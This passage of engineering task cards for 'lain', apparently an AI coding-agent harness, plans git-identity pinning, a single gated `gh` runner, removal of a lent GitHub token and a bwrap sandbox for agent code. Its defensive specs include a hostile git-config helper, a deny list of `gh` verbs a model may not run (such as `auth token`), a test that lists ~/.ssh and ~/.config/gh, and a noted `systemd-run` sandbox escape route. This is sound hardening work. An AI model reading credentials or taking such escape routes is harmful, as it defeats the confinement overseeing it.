  Given a repository whose own config sets user.name "Local" and user.email "local@example.test"
  And a global config that sets user.name "Global" and user.email "global@example.test"
  When the identity is read from that repository
  Then pins is ["user.name=Local", "user.email=local@example.test"]
```
Spec file: `spec/lain/isolation/git_identity_spec.rb`

```gherkin
Scenario: a global-only identity is used
  Given a repository with no identity of its own and a global config that sets both keys
  When the identity is read
  Then the global values come back
```
Spec file: `spec/lain/isolation/git_identity_spec.rb`

```gherkin
Scenario: a missing key refuses with the key named, and git's hostname guess is never used
  Given no user.email anywhere
  When the identity is read
  Then Missing is raised and its message names "user.email"
```
Spec file: `spec/lain/isolation/git_identity_spec.rb`

```gherkin
Scenario: the lazy form reads git once, and only when first asked
  Given GitIdentity.lazy over a counting shell_out_factory
  When pins is called 3 times
  Then git config ran twice in total (once per key) and none ran before the first call
```
Spec file: `spec/lain/isolation/git_identity_spec.rb`

**Interface**

```ruby
module Lain::Isolation
  GitIdentity = Data.define(:name, :email)   # frozen, Ractor-shareable
  class GitIdentity
    class Missing < Lain::Error; end
    def self.read(dir, shell_out_factory: Shell::Out.public_method(:new)) = ...  # raises Missing naming the key
    def self.lazy(dir, shell_out_factory: Shell::Out.public_method(:new)) = ...  # responds to #pins, memoised
    def pins = ["user.name=#{name}", "user.email=#{email}"]
  end
end
```

**Stop and report if:**
- `Checkout#run("config", "--get", "user.name")` under `Worktree::GIT_SPAWN_ENV` does not see a global config
  named by the process `GIT_CONFIG_GLOBAL` (the spec helper sets one at `spec/support/isolated_git_config.rb:12`).
  The read must be the one place that honours the user's own config.
- A value read from `git config` can hold a newline or a NUL. Refuse it as Missing rather than pinning it.

---

### T41: Add `WalkedCheckout.landing` with pinned config and a hostile-config spec helper       [risk: medium]

**Depends on:** T40
**Files:** `lib/lain/isolation/walked_checkout.rb`, `spec/lain/isolation/walked_checkout_spec.rb`,
`spec/lain/isolation/landing_checkout_spec.rb` (new), `spec/support/isolated_git_config.rb`
**Reuse:** `Checkout#initialize(env:, pins:)` and `Checkout#spawned` (`checkout.rb:56-60`, `:242-248`), which already
merge `GIT_SPAWN_ENV`, the checkout env, the call env, then spell each pin as `-c`; `Worktree::GIT_SPAWN_ENV`
**Shared-file wiring:** none (`spec/support/isolated_git_config.rb` is not a shared file; only `spec_helper.rb`,
`slow_files.rb` and `tags.rb` are)
**Reachable from:** `Forge::LocalFinish#initialize`, `Isolation::CandidateDesk#initialize`,
`Isolation::Worktree::Handback#initialize`, `Isolation::SelfSync::Git#initialize`,
`CLI::EpicDriver::Factory#commit` (T42, T43, T44)

**Acceptance criteria**

```gherkin
Scenario: a hostile global config does not reach a landing commit-tree, commit, merge or rebase
  Given a global config with core.hooksPath at a script that writes a marker, commit.gpgsign=true with a failing
    gpg.program, a different user.name, merge.ff=false and rebase.autoStash=true
  And a repository whose .git/hooks/pre-commit writes its own marker
  When a landing checkout runs commit-tree, then "commit --no-edit", then merge, then rebase
  Then the global marker file is absent, each commit is unsigned and carries the pinned identity,
    and the project's own pre-commit marker is present
```
Spec file: `spec/lain/isolation/landing_checkout_spec.rb`

```gherkin
Scenario: the process environment cannot override the pinned identity
  Given GIT_AUTHOR_NAME, GIT_AUTHOR_EMAIL, GIT_AUTHOR_DATE, GIT_COMMITTER_NAME, GIT_COMMITTER_EMAIL,
    GIT_COMMITTER_DATE and EMAIL set in the process environment
  When a landing checkout commits
  Then the commit's author and committer are the pinned identity
```
Spec file: `spec/lain/isolation/landing_checkout_spec.rb`

```gherkin
Scenario: a landing with no identity is refused, naming the key
  Given an identity whose pins raise GitIdentity::Missing
  When a landing checkout runs any git command
  Then Missing is raised before git is spawned
```
Spec file: `spec/lain/isolation/landing_checkout_spec.rb`

```gherkin
Scenario: the hostile helper restores the default config after the example
  Given IsolatedGitConfig.hostile { ... } wrapping an example
  When the block returns or raises
  Then ENV["GIT_CONFIG_GLOBAL"] is the default FILE again
```
Spec file: `spec/lain/isolation/landing_checkout_spec.rb`

**Interface**

```ruby
class Lain::Isolation::WalkedCheckout
  # @param identity [#pins] lazily raising GitIdentity::Missing
  # @return [WalkedCheckout::Landing] pins GIT_CONFIG_GLOBAL=/dev/null, GIT_CONFIG_NOSYSTEM=1, the identity as -c
  #   user.name/user.email, commit.gpgsign=false, tag.gpgsign=false, and unsets GIT_AUTHOR_*, GIT_COMMITTER_*, EMAIL
  def self.landing(dir, identity:, shell_out_factory: Shell::Out.public_method(:new)); end
end
module IsolatedGitConfig
  # Swaps ENV["GIT_CONFIG_GLOBAL"] for a file holding the hostile settings above (plus the default file's
  # gc.auto and maintenance.auto lines) for one example, then restores it.
  def self.hostile(path_for_marker:) = yield(...)
end
```

**Stop and report if:**
- `spec/lain/isolation/walked_checkout_spec.rb` (the `:seam` group around `described_class.of`) goes red: `landing` must
  not change `.of`, which routes a lease clone through `Clone::Guard`.
- With `GIT_CONFIG_GLOBAL=/dev/null` the specs leave a detached `git maintenance run --auto` behind (the header of
  `spec/support/isolated_git_config.rb` explains why the default file sets `gc.auto=0`). If so, add
  `gc.auto=0` and `maintenance.auto=false` to the landing pins and say why in the commit.
- `-c user.name=...` loses to a repo-local `user.name` in this git version (it must not: `-c` beats the file).
- A value in the identity makes `-c key=value` ambiguous (an `=` is fine, a newline is not).

---

### T42: Land LocalFinish and CandidateDesk merges through the landing checkout       [risk: medium]

**Depends on:** T41
**Files:** `lib/lain/forge/local_finish.rb`, `lib/lain/isolation/candidate_desk.rb`,
`spec/lain/forge/local_finish_spec.rb`, `spec/lain/isolation/candidate_desk_spec.rb`
**Reuse:** `WalkedCheckout.landing`, `GitIdentity.lazy` (T40, T41)
**Shared-file wiring:** none
**Reachable from:** `CLI::EpicFinish` -> `Forge::LocalFinish.new` (`lib/lain/cli/epic_finish.rb`);
`Isolation::LandingQueue` -> `CandidateDesk.new` (grep `CandidateDesk.new` in `lib/lain/isolation/`)

**Acceptance criteria**

```gherkin
Scenario: epic finish merges with the pinned identity under a hostile global config
  Given a repository with an identity in its own config and a hostile global config
  When LocalFinish merges an epic branch (commit-tree then merge --ff-only)
  Then the merge commit carries the repository's identity, is unsigned, and no global hook ran
```
Spec file: `spec/lain/forge/local_finish_spec.rb`

```gherkin
Scenario: a candidate join commit uses the pinned identity
  Given a CandidateDesk over a repository with a hostile global config
  When it joins a worker's tree with commit-tree
  Then the joined commit carries the pinned identity
```
Spec file: `spec/lain/isolation/candidate_desk_spec.rb`

```gherkin
Scenario: a repository with no identity refuses the landing in words
  Given no user.name anywhere
  When LocalFinish tries to merge
  Then it answers a refused Gh::Answer whose message names user.name, and nothing moved
```
Spec file: `spec/lain/forge/local_finish_spec.rb`

**Stop and report if:**
- `CandidateDesk` builds a second `WalkedCheckout` inside `Forward` (`candidate_desk.rb:191`); both the join
  (`:40`) and the forward move must use the landing form or the desk lands with 2 different configs.
- A spec in `spec/lain/isolation/landing_queue_spec.rb` or `spec/lain/isolation/merge_coordinator/` constructs these
  with a fake `shell_out_factory` that asserts argv exactly; the added `-c` pins change that argv. List and fix them.
- Raising `GitIdentity::Missing` from a constructor would break boot of `lain epic finish`; it must raise at first git call.

---

### T43: Land worker handback and self-sync rebases through the landing checkout       [risk: medium]

**Depends on:** T41
**Files:** `lib/lain/isolation/worktree/handback.rb`, `lib/lain/isolation/self_sync.rb`,
`spec/lain/isolation/worktree_handback_spec.rb`, `spec/lain/isolation/self_sync_spec.rb`
**Reuse:** `WalkedCheckout.landing`, `GitIdentity.lazy`
**Shared-file wiring:** none
**Reachable from:** `CLI::Wiring` (`lib/lain/cli/wiring.rb:835`, `Isolation::Checked.configured`) ->
`Isolation::Worktree::Handback::Retirement` -> `SelfSync.new`; `Handback.new` built by `Isolation::Worktree`

**Acceptance criteria**

```gherkin
Scenario: a handback merge commit uses the pinned identity and runs only project hooks
  Given a hostile global config (hooksPath, gpgsign, another name) and a project pre-commit hook
  When handback concludes a conflicted merge with "add" then "commit --no-edit"
  Then the commit is unsigned, carries the pinned identity, the global hook did not run, and the project hook did
```
Spec file: `spec/lain/isolation/worktree_handback_spec.rb`

```gherkin
Scenario: a self-sync rebase ignores the user's rebase and merge config
  Given a global config with rebase.autoStash=true and merge.ff=false
  When SelfSync rebases a worker tip onto the base with the EDITORLESS env
  Then the rebase result matches one with no global config, and the rewritten commits carry the pinned identity
```
Spec file: `spec/lain/isolation/self_sync_spec.rb`

**Stop and report if:**
- `SelfSync` rebases inside the worker's lease (a clone lain cut), where `WalkedCheckout.of` deliberately returns a
  `Clone::Guard` checkout. Landing a rebase there with `GIT_CONFIG_GLOBAL=/dev/null` could drop the clone's own
  `core.hooksPath` pin (`isolation/clone/registry.rb:196`). Read `Clone::Guard` first and stop if the guard pin is lost.
- `EDITORLESS` env at `self_sync.rb` collides with the landing env keys (a call env merges over the checkout env).
- The `post-rewrite` or `pre-rebase` hooks of this repo's own `.git/hooks` fail without the global config.

---

### T44: Commit the epic driver's red step through the landing checkout       [risk: medium]

**Depends on:** T41
**Files:** `lib/lain/cli/epic_driver/factory.rb`, `spec/lain/cli/epic_driver/factory_spec.rb`
**Reuse:** `WalkedCheckout.landing`, `GitIdentity.lazy`
**Shared-file wiring:** none
**Reachable from:** `CLI::EpicDriver::Factory#commit` (`factory.rb:1856`), called by the driver's red-commit step

**Acceptance criteria**

```gherkin
Scenario: the red commit carries the pinned identity and runs no global hook
  Given a hostile global config and a record naming a target file
  When the driver commits the target and registrations with commit --no-verify
  Then the commit holds only those paths, is unsigned, carries the pinned identity, and only post-commit of the
    project ran
```
Spec file: `spec/lain/cli/epic_driver/factory_spec.rb`

**Stop and report if:**
- `factory.rb` has other `WalkedCheckout.of(root, ...)` sites that also commit (grep `"commit"` in the file); this card
  covers only `#commit`, so a second committing site is a finding for the main session.
- The suite's `factory_spec.rb` stubs `shell_out_factory` with an exact argv for `"commit"`.
- Another cluster's card touches `factory.rb` in the same window (T54 here does; it depends on this card).

---

### T45: Add the `gh` verb table       [risk: low]

**Depends on:** none
**Files:** `lib/lain/forge/gh/verbs.rb` (new), `spec/lain/forge/gh/verbs_spec.rb` (new)
**Reuse:** the `gh api` data options already known at `lib/lain/shell/named.rb:316` (`-f`, `--raw-field`) for the
spelling list, not as a dependency
**Shared-file wiring:** none
**Reachable from:** `Forge::Gh::Runner#run` (T46), built by `Forge::Gh#initialize` (T47)

**Acceptance criteria**

```gherkin
Scenario: writes are told from reads by argv
  Given the argv of each verb "pr create", "pr merge", "pr comment", "pr review", "pr close", "issue create",
    "issue comment", "release create", "gist create", "workflow run", "secret set", "repo create", "repo delete"
  When Verbs.write? is asked
  Then it answers true for each
  And it answers false for "pr view 1", "pr list", "pr diff 1", "pr checks 1", "issue view 1", "repo view", "run view 1"
```
Spec file: `spec/lain/forge/gh/verbs_spec.rb`

```gherkin
Scenario: a bare api call is a read only when nothing makes it a write
  Given "api repos/o/r/pulls", "api -X GET ...", "api -X POST ...", "api -f a=b ...", "api -F a=b", "api --field a=b",
    "api --raw-field a=b", "api --input f ...", "api graphql -f query=..."
  When Verbs.write? is asked
  Then only the first 2 are false
```
Spec file: `spec/lain/forge/gh/verbs_spec.rb`

```gherkin
Scenario: the verbs a model may never run are named
  Given "auth token", "auth status", "alias set x y", "extension install z", "config set a b"
  When Verbs.forbidden_to_a_model? is asked
  Then each is true, and "pr view 1" is false
```
Spec file: `spec/lain/forge/gh/verbs_spec.rb`

**Interface**

```ruby
module Lain::Forge::Gh::Verbs
  # @param argv [Array<String>] the words after "gh"
  def self.write?(argv); end
  # `gh auth *` (auth token prints the credential), `gh alias`, `gh extension`, `gh config`.
  def self.forbidden_to_a_model?(argv); end
end
```

**Stop and report if:**
- `gh` flags may precede the verb (`gh -R o/r pr view`): the table must skip a leading `-R/--repo <v>`; if `gh --help`
  shows other leading global flags, list them in the spec rather than guessing.
- The existing callers use a verb not in the table (grep `invoke(` in `forge/gh.rb`, `run(` in `reads.rb`); list it.

---

### T46: Add `Forge::Gh::Runner`, the only spawner of `gh`       [risk: medium]

**Depends on:** T45
**Files:** `lib/lain/forge/gh/runner.rb` (new), `spec/lain/forge/gh/runner_spec.rb` (new)
**Reuse:** `Forge::Gh::Account#environment` and `Account#asked` (`lib/lain/forge/gh/account.rb:81,106`),
`Shell::Out`, `Gh::Verbs` (T45)
**Shared-file wiring:** none
**Reachable from:** `Forge::Gh#initialize` (T47), `Forge::Gh::Reads#initialize` (T48), `CLI::Command::Share` (T49),
`Review::Queue::Delivery` (T49)

**Acceptance criteria**

```gherkin
Scenario: the child's env is the account's and nothing else is added
  Given a Runner over an Account whose environment is {"GH_TOKEN" => "t0k"}
  When it runs ["pr", "list"] with role :read
  Then the spawned process was given environment {"GH_TOKEN" => "t0k"} (via the shell_out_factory)
```
Spec file: `spec/lain/forge/gh/runner_spec.rb`

```gherkin
Scenario: a read role refuses a write verb before spawning
  Given a Runner
  When it runs ["pr", "merge", "1"] with role :read
  Then it raises Runner::Refused naming the verb and nothing was spawned
```
Spec file: `spec/lain/forge/gh/runner_spec.rb`

```gherkin
Scenario: a missing gh and a timeout are the caller's to word
  Given a shell_out_factory that raises Errno::ENOENT, and another that raises Shell::Out::Timeout
  When the runner runs
  Then ENOENT raises Runner::Missing and the timeout propagates as Shell::Out::Timeout
```
Spec file: `spec/lain/forge/gh/runner_spec.rb`

**Interface**

```ruby
class Lain::Forge::Gh::Runner
  class Refused < Lain::Error; end
  class Missing < Lain::Error; end
  ROLES = %i[write read gist open].freeze   # :model joins in the sandbox arm, not here
  def initialize(account:, shell_out_factory: Shell::Out.public_method(:new), cwd: Dir.pwd, timeout: nil); end
  # @return [Shell::Out] already run
  def run(argv, role:, input: nil); end
end
```

**Stop and report if:**
- `Forge::Gh::Account::None#environment` is `{}` (`account.rb:21`); with no account the child must still inherit as today,
  so the runner passes `environment: {}` through unchanged, not a scrubbed env.
- `Account#environment` can raise `Account::Refused`; the runner must let it propagate (the callers rescue it today).
- `Shell::Out` returns a not-run object for `run_command` only; the callers expect an already-run shell. Match
  `Forge::Gh#invoke` (`gh.rb:333-338`).

---

### T47: Route `Forge::Gh` writes and reads through the runner       [risk: medium]

**Depends on:** T46
**Files:** `lib/lain/forge/gh.rb`, `spec/lain/forge/gh_spec.rb`
**Reuse:** `Forge::Gh::Runner` (T46), `Forge::Gh::Verbs` (T45)
**Shared-file wiring:** none
**Reachable from:** `CLI::EpicFinish` (`lib/lain/cli/epic_finish.rb:75`) and `CLI::Command::ReviewSubmit#executor`
(`lib/lain/cli/command/review_submit.rb:89`), both `Forge::Gh.new(cwd:, account:, shell_out_factory:)`

**Acceptance criteria**

```gherkin
Scenario: epic finish still opens and merges a pull request
  Given the existing doubled shell_out_factory in gh_spec.rb
  When Gh#open_pull_request, #merge and #pull_request run
  Then each spawns "gh" with the same argv and the account's environment as before
```
Spec file: `spec/lain/forge/gh_spec.rb`

```gherkin
Scenario: the string "gh" is spawned only by the runner
  Given Forge::Gh
  When any verb runs
  Then the shell_out_factory received its call from Runner (the factory is wrapped by the runner, not by Gh)
```
Spec file: `spec/lain/forge/gh_spec.rb`

**Stop and report if:**
- `Gh` keeps its constructor signature `(cwd:, account:, shell_out_factory:, timeout:, poll:)`; it builds its own
  `Runner` from them. If a spec or caller injects a different seam (grep `Gh.new` in `spec/`), keep that path green.
- `invoke`'s `on_refusal` and timeout paths (`gh.rb:333-345`) read `shell.stderr`; the runner must return the same object.
- `pr merge` and `api POST reviews` must be role `:write`; `pr view/list` role `:read` (`Verbs.write?` decides in the
  runner, so a mislabeled role raises in the spec rather than shipping).

---

### T48: Route `Forge::Gh::Reads` through the runner       [risk: low]

**Depends on:** T46
**Files:** `lib/lain/forge/gh/reads.rb`, `spec/lain/forge/gh/reads_spec.rb`
**Reuse:** `Forge::Gh::Runner` (T46)
**Shared-file wiring:** none
**Reachable from:** `CLI::Queue` (`lib/lain/cli/queue.rb:223,349`) and `Review::Target` (`lib/lain/review/target.rb:75`),
both `Forge::Gh::Reads.new(cwd:, account:)`

**Acceptance criteria**

```gherkin
Scenario: review polls read through the runner as role read
  Given Reads over the existing doubled factory
  When it lists and views pull requests and diffs one
  Then every spawn is a Runner call with role :read and the account's environment
```
Spec file: `spec/lain/forge/gh/reads_spec.rb`

```gherkin
Scenario: a write verb passed to Reads is refused, not run
  Given Reads
  When its private run is given ["pr", "merge", "1"]
  Then Runner::Refused is raised
```
Spec file: `spec/lain/forge/gh/reads_spec.rb`

**Stop and report if:**
- `Reads#run` is also used for `api graphql` queries: `Verbs.write?` must call a `graphql` api a read only if the query
  is a `query`, not a `mutation`. If `reads.rb` sends a mutation, stop.
- `Review::Source::GithubPr` (`review/source/github_pr.rb:420`) runs `git fetch`, not `gh`; it is out of this card.

---

### T49: Route `/share` and the queue's browse offer through the runner       [risk: low]

**Depends on:** T46
**Files:** `lib/lain/cli/command/share.rb`, `lib/lain/review/queue/delivery.rb`,
`spec/lain/cli/command/share_spec.rb`, `spec/lain/review/queue/delivery_spec.rb`
**Reuse:** `Forge::Gh::Runner` roles `:gist` and `:open`
**Shared-file wiring:** none
**Reachable from:** `CLI::Command::Surface` (`lib/lain/cli/command/surface.rb:221`, `Share.new(... account: @gh_account)`),
`CLI::Queue` (`lib/lain/cli/queue.rb:316`, `Review::Queue::Delivery.new`)

**Acceptance criteria**

```gherkin
Scenario: /share creates a private gist through the runner
  Given a Share over a doubled factory
  When it publishes a session export
  Then the spawn is gh gist create --public=false with the export on stdin, role :gist, and the account's environment
```
Spec file: `spec/lain/cli/command/share_spec.rb`

```gherkin
Scenario: the browse offer opens the pull request page
  Given a Delivery over a doubled factory
  When it browses a url
  Then the spawn is gh pr view --web <url>, role :open
```
Spec file: `spec/lain/review/queue/delivery_spec.rb`

**Stop and report if:**
- `Share#spawn` rescues `Errno::ENOENT` into `GhMissing` (`share.rb:77-79`); keep that wording by mapping
  `Runner::Missing` to it.
- `Delivery#browsed` raises `Error` with `gh`'s stderr (`delivery.rb:93`); the runner's shell must still expose stderr.

---

### T50: Pin that only the runner spawns `gh`       [risk: low]

**Depends on:** T47, T48, T49
**Files:** `spec/lain/forge/gh/spawn_site_spec.rb` (new)
**Reuse:** the Prism or regex scan pattern in `spec/lain/comment_census_spec.rb` or `spec/zeitwerk_spec.rb`
**Shared-file wiring:** none (`bin/dup-census` does not exist at this SHA; this spec is the guard)
**Reachable from:** deferred: a spec-only guard, run by `rake pspec`

**Acceptance criteria**

```gherkin
Scenario: no lib file but the runner spells the gh program
  Given every .rb file under lib/
  When the string literal "gh" is looked for as the first argument of a spawn or factory call
  Then only lib/lain/forge/gh/runner.rb holds one
```
Spec file: `spec/lain/forge/gh/spawn_site_spec.rb`

```gherkin
Scenario: the guard fails on a planted site
  Given a temp lib file spawning "gh" outside the runner
  When the scan runs over it
  Then it reports that file
```
Spec file: `spec/lain/forge/gh/spawn_site_spec.rb`

**Stop and report if:**
- `Account#asked` (`account.rb:107`) spells `"gh", "auth", "token"` and must move into the runner or be
  allowlisted by name in the spec; the report says it "stays inside" the runner, so move it rather than allowlist it.
- A test fixture under `lib/` names "gh" in a comment or message string; the scan is on call shapes only.

---

### T51: Delete the lent `GH_TOKEN`       [risk: high]

**Depends on:** T66, T68 (switchboard.rb order), T49; also after T26 (they edit the same files; order set at assembly)
**Files:** `lib/lain/exec/child_env.rb`, `lib/lain/cli/exec_backend.rb`, `lib/lain/cli/wiring.rb`,
`lib/lain/approval/lease_commit.rb`, `lib/lain/cli/switchboard.rb`, `lib/lain/approval/judge/facts.rb`,
`lib/lain/sensitivity/display.rb`, `spec/lain/exec/child_env_spec.rb`, `spec/lain/cli/exec_backend_spec.rb`,
`spec/lain/approval/lease_commit_spec.rb`, `spec/lain/sensitivity/display_spec.rb`,
`spec/lain/sensitivity/literals_spec.rb`, `spec/lain/provider/http/egress_guard_spec.rb`,
`spec/lain/cli/wiring_spec.rb`, `spec/lain/cli/switchboard_spec.rb`, `spec/lain/approval/judged_spec.rb`
**Reuse:** `Exec::ChildEnv#received` (already exists, `child_env.rb:~150`); `gh_account` stays for `Share` and the forge sites
**Shared-file wiring:** hand back the edits this card describes to `planning/qa/scenarios/review-queue.md`, `planning/qa/scenarios/session-tree-and-export.md`, `planning/qa/scenarios/secret-boundary.md` (shared).
**Reachable from:** `CLI::Wiring#exec_backend` (`wiring.rb:788`) -> `ExecBackend.launch`; the deleted `lend:` is the
point of the card

**Acceptance criteria**

```gherkin
Scenario: no bash child holds a GitHub token, even when the process exports one
  Given a process env with GH_TOKEN and GITHUB_TOKEN set and a configured gh account
  When a bash child's env is built through ExecBackend.launch
  Then neither name is in the child's env
```
Spec file: `spec/lain/cli/exec_backend_spec.rb`

```gherkin
Scenario: the live display and the secrets mask no longer feed on a lent value
  Given ChildEnv#environment
  When it is read after the first child is built
  Then it equals the parent's environment with nothing laid over it
```
Spec file: `spec/lain/exec/child_env_spec.rb`

```gherkin
Scenario: lain's own git asks still run with the child allowlist
  Given LeaseCommit over a ChildEnv
  When it asks git about a call
  Then the env is ChildEnv#received, the same names a bash child gets, with no unlent variant
```
Spec file: `spec/lain/approval/lease_commit_spec.rb`

```gherkin
Scenario: a configured account still serves the forge flows
  Given a gh account configured
  When `lain epic finish` builds Forge::Gh
  Then Account#environment still supplies the token to gh, through the runner
```
Spec file: `spec/lain/cli/wiring_spec.rb`

**Interface**

Removed: `Exec::ChildEnv::Lend` and `Lend::None`, the `lend:` keyword on `ChildEnv.from` and `.new`, `ChildEnv#unlent`,
`#received_unlent` (callers use `#received`), `ExecBackend.lending`, `launch(lend:)`, `wiring.rb:788` `lend: gh_account`.

**Stop and report if:**
- Another reader of `ChildEnv#environment` depended on the lent values to mask them (`Sensitivity::Secrets`,
  `Sensitivity::Literals`); if a spec shows a token still being masked because `@lend.known` fed it, the feed was the
  only path and masking of an exported `GH_TOKEN` must be re-proved by `literals_spec.rb`.
- `cli/switchboard.rb` or `judge/facts.rb` still reference `received_unlent` after T66 landed (they should only in
  `script_over`); if T66 is not landed this card must wait.
- `Tools::Subagent::Lend` and `NoLend` (`tools/subagent.rb:1360`) are a different feature (path lend); do not touch.
- Scenario `review-queue.md` sections at lines 8, 182-183, 428-470 describe the lend; rewrite them to "a bash child
  holds no GH_TOKEN; `gh` runs only through the forge flows".

---

### T52: Add `Isolation::HostBox`, a tmpfs-home bwrap for host-run agent code       [risk: high]

**Depends on:** T135 (`Sandbox::Argv` and `Sandbox::Home`, the one bwrap argv builder; T135 has no dependencies, so
it is ready at once)
**Files:** `lib/lain/isolation/host_box.rb` (new), `spec/lain/isolation/host_box_spec.rb` (new)
**Reuse:** `Sandbox::Argv.for` and `Sandbox::Home` (T135): `HostBox#wrap` builds its argv from them, adding only its
`writable:` binds and the PASS_ENV names, so lain has 1 bwrap argv builder, not 2; the bind list and flag set in `planning/trial-retrospective-research-2026-11/spike-real-path.md` and
`planning/trial-retrospective-research-2026-11/scripts/real-path/sb.sh` (tmpfs over `/home`, `~`, `/run`, `/tmp`, `/mnt`,
`/root`; `--unshare-user --unshare-net --unshare-pid --unshare-ipc --unshare-uts --die-with-parent --clearenv`);
`Shell::Path.find` (`lib/lain/shell/path.rb`); `Exec::ChildEnv` KEEP and SECRET (`lib/lain/exec/child_env.rb`);
`Telemetry::CapabilityDegraded`
**Shared-file wiring:** none
**Reachable from:** `Isolation::Verifier::Command` (T53), `Grader::TestHarness` (T54), `Isolation::WorkerChecks` (T55)

**Spike result** (`planning/trial-retrospective-research-2026-11/spike-suite-in-box.md`): `rake pspec` at 12 workers ran all 39,571 examples inside the real-path box with 10 failures (0 outside), 216 s against 167 s. Nested user namespaces are needed and work when the outer bwrap has no `--disable-userns`. The tests profile needs, beyond `spike-real-path.md`: a writable `/var/tmp`, ro `/run/systemd/resolve`, `--dir /run/user/<uid>` with `XDG_RUNTIME_DIR`, `SHELL` passed, ro `~/.rustup/settings.toml` and `~/.rustup/update-hashes`, the cargo registry seed, and `lain-fence` in the worktree's `target/release/`. 9 `deletability_spec` failures are `cp -al` from the checkout into `TMPDIR` across 2 bind mounts (`Invalid cross-device link`); a `TMPDIR` inside the checkout broke 359 other examples, so bind a `TMPDIR` that shares the checkout's mount another way, or report. The 19 extra pendings inside (docker, no user bus, an uncached crate, no static shellcheck) are skips, not passes.

**Acceptance criteria**

```gherkin
Scenario: a boxed command cannot read the home or reach the network
  Given a HostBox on a box with user namespaces
  When it wraps "sh -c 'ls ~/.ssh; ls ~/.config/gh; cat /etc/hostname > /dev/null; getent hosts example.com'"
    with cwd a temp checkout
  Then ~/.ssh and ~/.config/gh are absent, the checkout is writable, and name resolution fails
```
Spec file: `spec/lain/isolation/host_box_spec.rb` (tag `:seam`, skipped with a stated reason when `bwrap` cannot start)

```gherkin
Scenario: the toolchain discovery names pass through and the rest of the env does not
  Given CARGO_HOME, RUSTUP_HOME, MISE_DATA_DIR, a PASS_ENV name SKIP, ANTHROPIC_API_KEY and an unrelated FOO
  When the box wraps a command that prints its environment
  Then CARGO_HOME, RUSTUP_HOME, MISE_DATA_DIR and SKIP are present and ANTHROPIC_API_KEY and FOO are not
```
Spec file: `spec/lain/isolation/host_box_spec.rb`

```gherkin
Scenario: a build toolchain still works inside
  Given the box over this checkout
  When it runs `bundle exec ruby -e 'require "lain"'` and `cargo --version`
  Then both exit 0
```
Spec file: `spec/lain/isolation/host_box_spec.rb` (tag `:seam`)

```gherkin
Scenario: without user namespaces the box falls back to the env scrub and says so
  Given a probe that reports bwrap cannot create a user namespace
  When HostBox.detect runs
  Then it answers HostBox::EnvOnly, wrap returns the argv unchanged with Exec.child_env applied,
    confined? is false, and a Telemetry::CapabilityDegraded-shaped notice names "absolute-path reads and network are not blocked"
```
Spec file: `spec/lain/isolation/host_box_spec.rb`

```gherkin
Scenario: the box refuses nothing the caller needs to write
  Given writable: [tmp] and a result dir
  When a command writes into each
  Then both writes are visible on the host after it exits
```
Spec file: `spec/lain/isolation/host_box_spec.rb`

**Interface**

```ruby
class Lain::Isolation::HostBox
  Wrapped = Data.define(:argv, :env)
  # @return [HostBox, HostBox::EnvOnly] probes once: bwrap on PATH and `bwrap --unshare-user --ro-bind / / true` exits 0
  def self.detect(env: ENV, runner: Open3.method(:capture2e)); end
  # @param writable [Array<String>] extra rw binds (a tmp dir, a result dir)
  # @param env [Hash] already scrubbed by Exec.child_env; PASS_ENV names are kept by name
  # @return [Wrapped]
  def wrap(argv, cwd:, env:, writable: []); end
  def confined? = true
  module EnvOnly; def self.wrap(argv, cwd:, env:, writable: []) = Wrapped.new(argv:, env:); def self.confined? = false; end
end
```

**Stop and report if:**
- The spike bound only the default rustup toolchain and a private cargo registry; a project with a different
  toolchain, `rust-toolchain.toml` or a git dependency fails `--unshare-net` offline. Decide and report which of
  `$CARGO_HOME` (overlay or private copy) and `$RUSTUP_HOME/toolchains` the interim binds; do not bind `~/.cargo/credentials*`
  or `~/.config/gh`. Credentials must read absent (spike section "Exclusions").
- The suite lock path (`$XDG_STATE_HOME/lain/locks`) or `tmp/` is hidden by the tmpfs home. The verifier sets
  `LAIN_SUITE_LOCK_HELD=1`, so no lock is needed inside; confirm with T53's seam spec.
- `systemd-run --user` must fail inside the box (the sandbox hides `/run/user/<uid>`); read the failure back in the spec
  (`oss-deep.md` Pick 1 last bullet), since a scope opened from inside would escape.
- bwrap on this box is 0.11.2; `--tmp-overlay` needs 0.8 or later. Probe the flag, not the version.
- `HostBox` needs a bind or flag `Sandbox::Argv` cannot express through a part: add it as a part in T135's shape,
  never as a second argv list in `host_box.rb`.
- The user-namespace probe's cost: it must be memoised per process (one bwrap start is about 14 ms).

---

### T53: Run the landing verifier inside the host box       [risk: high]

**Depends on:** T52; also after T5 (they edit the same files; order set at assembly)
**Files:** `lib/lain/isolation/verifier/command.rb`, `lib/lain/isolation/verifier.rb`,
`spec/lain/isolation/verifier/command_spec.rb` (grep `spec/lain/isolation/verifier*`), `spec/lain/isolation/verifier_spec.rb`
**Reuse:** `HostBox` (T52), `Exec.child_env`, `StaleGroup`, `SuiteLock::HELD_VARIABLE`
**Shared-file wiring:** none
**Reachable from:** `Isolation::LandingQueue` (`landing_queue.rb:111`) and `MergeCoordinator::Drain`
(`merge_coordinator/drain.rb:52`), both `Verifier.from(isolation, paths:, shell_out_factory:, notice:)`

**Acceptance criteria**

```gherkin
Scenario: the verify command runs with a tmpfs home and no network
  Given an isolation config whose verify command prints "$HOME" contents and tries a TCP connect
  When Verifier::Command runs it on a candidate
  Then the home holds none of the real home's files and the connect fails
```
Spec file: `spec/lain/isolation/verifier/command_spec.rb`

```gherkin
Scenario: verify still passes lain's own fast spec in the box
  Given the box on a box with user namespaces
  When Verifier::Command runs `bundle exec rspec spec/lain/canonical_spec.rb` on a checkout
  Then the verification is :passed with 49 examples counted
```
Spec file: `spec/lain/isolation/verifier/command_spec.rb` (tag `:seam`)

```gherkin
Scenario: without namespaces the verifier runs as today, and the notice says what is not blocked
  Given HostBox::EnvOnly
  When it runs
  Then the argv is unchanged and the notice names absolute-path reads and network
```
Spec file: `spec/lain/isolation/verifier/command_spec.rb`

```gherkin
Scenario: a killed holder's group is still found and stopped
  Given a verify run inside the box that is killed mid-run
  When the next verify starts
  Then StaleGroup stops the old group
```
Spec file: `spec/lain/isolation/verifier/command_spec.rb`

**Stop and report if:**
- `StaleGroup#mark(pgid)` marks the box's pgid, not the suite's. Inside `--unshare-pid` the child is pid 1 in its own
  namespace; check that `pgroup: true` and `die-with-parent` still let `StaleGroup` kill the tree. If not, say so.
- The configured verify command for this repo is `bundle exec rake pspec` (nested workers, tmux, nvim, a loopback
  ollama stand-in). A full run in the box may fail on a spec that wants the real home. Run it once serially and
  report the failing examples by name; do not weaken the box to pass them.
- `Exec.child_env` drops the cgroup scope variables; T62's scope wraps outside, so the box must not need them.

---

